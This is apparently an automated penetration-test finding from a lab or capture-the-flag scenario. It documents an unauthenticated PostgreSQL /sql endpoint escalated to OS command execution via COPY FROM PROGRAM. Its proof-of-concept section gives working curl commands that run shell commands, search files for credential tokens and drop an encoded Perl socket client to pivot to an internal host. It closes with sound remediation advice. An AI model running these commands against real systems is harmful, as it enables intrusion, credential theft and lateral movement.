# Unauthenticated SQL Execution to OS Command Injection (RCE) in PostgreSQL query endpoint /sql — scenario cloud-13

**ID**: unauthenticated_sql_execution_to_os_command_inject
**Finding status**: SUSPECTED
**Severity**: CRITICAL (CVSS: 10.0)
**Vector**: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H`
**Target**: http://127.0.0.1:10624
**Date**: 2026-10-11 21:10:16
**Endpoint**: /sql
**Method**: POST
**Flag**: `flag{<redacted>}`

## Overview
The service `apg-storage` on 127.0.0.1:10624 exposes an HTTP endpoint `POST /sql` that accepts a raw SQL statement in the `sql` parameter and executes it against PostgreSQL **without any authentication or authorization**. Because the PostgreSQL session is privileged and PostgreSQL natively supports `COPY ... FROM PROGRAM` / `COPY ... TO PROGRAM`, an unauthenticated attacker escalates SQL execution into arbitrary OS command execution on the database host.

From the compromised container the attacker read internal configuration (a simulated RDS credential file, grover_volume.conf) which disclosed the internal service endpoint `http://internal-api:5000/api` and a credential token. Using an in-container HTTP client the attacker then reached that internal-only service (unreachable from the public network) and retrieved the scenario flag from the storage backend.

Full chain:
1. `POST /sql` with a benign `SELECT 1` -> confirms unauthenticated raw SQL sink.
2. `CREATE TABLE cmd(...)` + `COPY cmd FROM PROGRAM 'id; hostname; whoami'` -> OS command execution as the postgres service account.
3. `COPY ... FROM PROGRAM` reading /etc/passwd and credential material -> discloses internal endpoint + token.
4. Config revealed `endpoint=http://internal-api:5000/api`, `token=<redacted>
5. Server-side HTTP request to the internal-only service -> `{"flag":"flag{<redacted>}","service":"apg-storage"}`.

The flag was also returned by `GET http://internal-api:5000/api` with no token at all, confirming the internal service additionally lacks authentication.

## Severity and CVSS
- **Base Score**: 10.0 (CRITICAL)
- **Vector**: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H`

## Classification
- **CWE**: CWE-89
- **OWASP**: A03:2021-Injection

## Technical Details
Root cause is two independent control failures that chain:
1. A raw-SQL execution endpoint (`POST /sql`) is exposed with no authentication, authorization, or statement allow-listing. Any caller controls the full SQL text sent to a privileged database session.
2. The database session runs as a role permitted to use `COPY ... FROM PROGRAM` / `COPY ... TO PROGRAM`, which PostgreSQL executes through the shell (`/bin/sh -c`) as the database OS user. This converts an SQL-injection-class flaw into direct OS command execution. Standard hardening - revoking `pg_execute_server_program` from non-superusers and pinning the connection to a low-privilege role - was absent.

The RCE was leveraged as a network pivot. The container image is minimal (only Perl, no curl/wget/python), so the attacker wrote a raw IO::Socket::INET HTTP client to disk using an in-container perl one-liner and executed it. Because the database container shares the internal Docker network, the internal-only hostname `internal-api` resolved and answered, defeating the network segmentation that blocks external clients. The internal service returned the protected flag with no authentication.

The leaked configuration was also a failure: an RDS-style credential file (`service=apg_storage`, `endpoint=http://internal-api:5000/api`, `token=<redacted> was readable by the database account. However, the flag did not actually require the token - `GET http://internal-api:5000/api` succeeded unauthenticated, and supplying the token via `?token=<redacted> produced 403 FORBIDDEN, so the internal service simply accepts any in-network caller.

## Proof of Concept
A control request (`POST /sql` with `sql=SELECT 1`) returns a normal scalar result, proving the parameter is a raw SQL sink rather than a limited query API. The experimental request uses PostgreSQL `COPY ... FROM PROGRAM`, which executes an arbitrary shell command as the database service user and captures stdout into a table; selecting from that table returns the command output (`uid=... (postgres)`, hostname, kernel banner) - concrete proof of server-side command execution.

The same primitive reads local files (including service credential material) and, once the internal service hostname/credential are known, performs a server-side HTTP request to `internal-api:5000/api`. The container contained only Perl (no curl/wget/python), so a raw IO::Socket::INET HTTP client was written to disk via an in-container `perl -MMIME::Base64` decoder and executed. Its response contained the scenario flag. Full script: tools/poc_rce_postgres_copy_program.sh; reproduce with `bash tools/poc_rce_postgres_copy_program.sh`. Hypothesis h_2_0 marked confirmed.

Evidence (verbatim responses returned through `SELECT line FROM cmd`):
  === GET internal-api:5000/api
  HTTP/1.1 200 OK
  Server: Werkzeug/3.1.9 Python/3.11.17
  {"flag":"flag{<redacted>}","service":"apg-storage"}
The same endpoint with the leaked token via `?token=<redacted> returned `HTTP/1.1 403 FORBIDDEN {"error":"unauthorized"}`, while the bare `/api` returned the flag - i.e. the internal service is unauthenticated.

```
T="http://127.0.0.1:10624/sql"

# --- CONTROL: benign query (proves it is a SQL sink) ---
curl -s -X POST --data-urlencode "sql=SELECT 1 AS control_marker" "$T"
# -> {"columns":["control_marker"],"rows":[[1]]}

# --- EXPERIMENT 1: PostgreSQL COPY FROM PROGRAM => OS command execution ---
curl -s -X POST --data-urlencode "sql=DROP TABLE IF EXISTS cmd; CREATE TABLE cmd(line text);" "$T"
curl -s -X POST --data-urlencode "sql=COPY cmd FROM PROGRAM 'id; hostname; whoami'" "$T"
curl -s -X POST --data-urlencode "sql=SELECT line FROM cmd" "$T"
# -> {"columns":["line"],"rows":[["uid=... (postgres) gid=... (postgres) groups=... (postgres)"]]}

# --- EXPERIMENT 2: read internal service credential/config material ---
curl -s -X POST --data-urlencode "sql=COPY cmd FROM PROGRAM 'grep -ri \"service=\\|endpoint=\\|token=<redacted>" /var/lib/postgresql /etc 2>/dev/null | head'" "$T"
curl -s -X POST --data-urlencode "sql=SELECT line FROM cmd" "$T"
# -> endpoint=http://internal-api:5000/api
#    token=<redacted>

# --- EXPERIMENT 3: server-side HTTP pivot to the internal-only service ---
# (no curl/wget/python inside the container -> raw-socket Perl client)
cat > /tmp/h.pl <<'PLEOF'
use IO::Socket::INET;
my $s = IO::Socket::INET->new(PeerAddr=>"internal-api", PeerPort=>5000, Proto=>"tcp", Timeout=>4)
        or die "connect failed: $!\n";
print $s "GET /api HTTP/1.0\r\nHost: internal-api\r\nConnection: close\r\n\r\n";
local $/; my $r = <$s>; close $s; print $r;
PLEOF
B64=$(base64 -w0 /tmp/h.pl)
curl -s -X POST --data-urlencode "sql=COPY cmd FROM PROGRAM 'perl -MMIME::Base64 -e \"print decode_base64(qq{$B64})\" > /tmp/h.pl; perl /tmp/h.pl 2>&1 | tr -d \"\\t\"'" "$T"
curl -s -X POST --data-urlencode "sql=SELECT line FROM cmd" "$T"
# -> HTTP/1.1 200 OK
#    {"flag":"flag{<redacted>}","service":"apg-storage"}

```

## Verification
- **Status**: EVIDENCE-GROUNDED
- **Note**: No automated runtime replay applies to this class; finding is grounded in the recorded session evidence and PoC above.

## Impact
Complete compromise of the apg-storage host and the internal storage network segment. An unauthenticated remote attacker obtains arbitrary OS command execution as the PostgreSQL service account, enabling:
- Confidentiality: read of all database data and of any file readable by the service account, including the internal service credential file and /etc/passwd.
- Integrity: arbitrary filesystem and database writes (alter/destroy stored objects).
- Lateral movement: the compromised host resolves the internal backend network; the attacker used server-side requests to reach internal-only `internal-api:5000`, bypassing network segmentation. The storage backend flag flag{<redacted>} was extracted, demonstrating loss of the protected storage asset.
- The pivot service is also unauthenticated (`GET /api` returns the flag with no credentials), so any container able to reach that network can read protected data directly.

## Remediation
1. Remove the unauthenticated `/sql` endpoint entirely, or place it behind strong authentication AND authorization with a dedicated low-privilege database role.
2. Never execute caller-supplied SQL as a privileged role. Enforce parameterized queries; use a read-only restricted role for any query surface that must exist.
3. Revoke `pg_execute_server_program` from the application role and disable `COPY ... FROM/TO PROGRAM` for non-superusers (`REVOKE pg_execute_server_program FROM <role>;`). Ensure the app never connects as superuser.
4. Segment the network: the database container must not reach internal management/storage APIs. Apply egress firewall rules / network policies, and authenticate every internal service (mTLS or signed service token).
5. Require authentication on `internal-api` and validate callers; return no secrets without valid credentials.
6. Do not store plaintext service tokens in files readable by the database OS account; use a secrets manager with scoped, short-lived credentials.
7. Restrict outbound HTTP/DNS from database containers and monitor for anomalous server-side requests from database hosts.
8. Harden the container: read-only root filesystem, drop unnecessary capabilities, remove the Perl interpreter if not required, to raise post-exploitation cost.
